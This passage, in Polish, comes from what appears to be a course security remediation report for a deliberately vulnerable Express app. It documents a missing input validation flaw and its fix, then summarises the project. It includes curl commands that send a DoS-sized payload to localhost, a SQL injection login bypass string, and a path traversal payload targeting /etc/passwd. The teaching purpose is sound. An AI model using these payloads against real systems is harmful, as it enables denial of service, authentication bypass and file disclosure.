Statyczna analiza `routes/auth.js`: `loginLimiter`, `registerLimiter`, `windowMs: 15 * 60 * 1000`, `max: 10` → wszystkie **PASS**.

### 5. Pozostałe ryzyko / uwagi

`express-rate-limit` domyślnie używa pamięci in-process — po restarcie liczniki resetują się. W produkcji wymagany store zewnętrzny (Redis). Dla pełnej ochrony przed rozproszonym brute force — WAF lub blokada po nazwie użytkownika (nie tylko IP).

---

## #17 — Brak walidacji wejścia

**OWASP Top 10 2021:** A04 Insecure Design  
**CWE:** CWE-20  
**Plik(i):** `routes/auth.js`, `routes/posts.js`

### 1. Jaka luka

Żadne pole formularza nie miało walidacji długości ani formatu. Możliwe skutki: przepełnienie kolumn tekstowych w bazie, DoS przez wielkie payloady, zapis śmieciowych danych, brak polityki haseł.

### 2. Jak została wykorzystana

```bash
# DoS — ogromny payload do bazy
curl -X POST http://localhost:3000/posts/new \
  -d "title=$(python3 -c 'print("A"*1000000)')&body=x"

# Rejestracja z pustym hasłem
curl -X POST http://localhost:3000/register \
  -d "username=x&password=&email=bad"
```

### 3. Jak została usunięta

**auth.js** — walidacja rejestracji:
```js
const USERNAME_RE = /^[a-zA-Z0-9_]{3,30}$/;
const EMAIL_RE    = /^[^\s@]+@[^\s@]+\.[^\s@]+$/;

if (!USERNAME_RE.test(username))        → błąd
if (password.length < 8 || > 128)      → błąd
if (email && !EMAIL_RE.test(email))     → błąd
// Sprawdzenie duplikatu username przed zapisem
```

**posts.js** — limity długości:
```js
title: 1–200 znaków
body:  1–5000 znaków
comment body: 1–1000 znaków
// + .trim() przed zapisem do bazy
```

Formularze HTML: atrybuty `maxlength` jako pierwsza linia obrony po stronie klienta.

### 4. Jak zweryfikowano poprawkę

```js
/^[a-zA-Z0-9_]{3,30}$/.test('ab')              // → false ✅ (za krótki)
/^[a-zA-Z0-9_]{3,30}$/.test('hacker<script>')  // → false ✅ (niedozwolone znaki)
/^[a-zA-Z0-9_]{3,30}$/.test('a'.repeat(31))    // → false ✅ (za długi)
/^[a-zA-Z0-9_]{3,30}$/.test('admin')           // → true  ✅
```

### 5. Pozostałe ryzyko / uwagi

Walidacja inline to minimum. W większym projekcie rekomendowana biblioteka (np. `joi`, `zod`) dla spójności reguł między routes. Walidacja email regex jest celowo prosta — pełna walidacja wymaga weryfikacji przez wysłanie maila.

---

## Podsumowanie końcowe

- **Naprawione: 17 / 17** ✅
- Pozostałe otwarte: 0
- Czas pracy (6 iteracji): ~120 min

### Wnioski

Projekt pokazał, że podatności rzadko występują w izolacji — SQLi w logowaniu był sprzężony z brakiem bcrypt, IDOR z XSS w profilu, mass assignment z brakiem RBAC. Naprawy iteracyjne pozwoliły zrozumieć każdy problem indywidualnie i zobaczyć jak warstwy bezpieczeństwa (prepared statements, bcrypt, middleware auth, helmet, CSRF, rate limiting) razem budują defensywną architekturę.

### Top 3 do demonstracji na zajęciach

1. **SQLi bypass logowania** (#1) — efektowny, prosty payload `' OR '1'='1`, naprawiony jedną linią
2. **Stored XSS → kradzież sesji** (#5/#6) — widoczny efekt w przeglądarce, jeden znak różnicy (`<%-` vs `<%=`)
3. **Path Traversal** (#11) — intuicyjny atak `../../../../etc/passwd`, naprawiony przez lookup po ID zamiast nazwy z URL
